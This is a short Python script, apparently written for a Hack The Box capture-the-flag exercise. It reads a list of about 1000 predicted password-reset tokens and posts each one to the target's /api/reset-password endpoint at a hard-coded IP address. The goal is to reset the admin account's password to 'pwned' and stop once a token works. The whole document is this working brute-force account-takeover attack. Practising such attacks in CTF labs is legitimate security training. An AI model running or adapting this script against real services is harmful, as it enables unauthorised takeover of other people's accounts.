with open("/home/pyload/ctf/tokio/web_predictable/tokens", "r") as file:
    tokens = file.read().strip().split("\n")
    print(tokens)

    #now send all tokens to the server, this looks like bruteforcing but i only have 1000 tokens so it is feasible
    import requests
    for token in tokens:
        r = requests.post(f"http://83.136.254.202:36855/api/reset-password", json={
            "email": "admin@hackthebox.com",
            "token": token,
            "newPassword": "pwned"
        }, headers={
            "Content-Type": "application/json"
        })
        if r.status_code == 200:
            if r.json().get("success"):
                print(f"Found valid token: {token}")
                break
            else:
                print(r.json())